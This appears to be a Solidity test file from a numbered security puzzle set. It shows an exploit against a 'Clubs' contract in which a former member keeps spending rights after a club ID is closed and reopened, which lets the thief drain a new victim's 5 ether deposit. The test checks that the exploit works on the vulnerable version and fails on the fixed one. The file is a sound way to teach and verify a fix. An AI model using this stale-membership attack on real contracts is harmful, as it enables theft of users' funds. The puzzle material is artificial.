// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Clubs} from "../src/Clubs.sol";
import {ClubsFixed} from "../src/ClubsFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function warp(uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IC { function open(uint256) external; function addMember(uint256, address) external; function deposit(uint256) external payable; function spend(uint256, address payable, uint256) external; function close(uint256) external; }
contract Puzzle026Test {
    address thief = address(0xBAD); address victim = address(0xB0B);
    function _deploy(bool f) internal returns (IC k) { k = f ? IC(address(new ClubsFixed())) : IC(address(new Clubs())); vm.deal(victim, 5 ether); }
    function exploitExt(IC k) external { vm.prank(thief); k.open(7); vm.prank(thief); k.close(7); vm.prank(victim); k.open(7); vm.prank(victim); k.deposit{value: 5 ether}(7); vm.prank(thief); k.spend(7, payable(thief), 5 ether); }
    function test_exploitWorksOnVulnerable() public { IC k = _deploy(false); this.exploitExt(k); require(thief.balance == 5 ether, "old member drained the new club"); }
    function test_exploitFailsOnFixed() public { IC k = _deploy(true); bool ok; try this.exploitExt(k) { ok = true; } catch {} require(!ok && thief.balance == 0 && victim.balance == 5 ether, "safe"); }
    function _normal(IC k) internal { address m = address(0xA11CE); address shop = address(0xD00D); vm.prank(victim); k.open(1); vm.prank(victim); k.addMember(1, m); vm.prank(victim); k.deposit{value: 2 ether}(1); vm.prank(m); k.spend(1, payable(shop), 2 ether); require(shop.balance == 2 ether, "spent"); vm.prank(victim); k.close(1); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
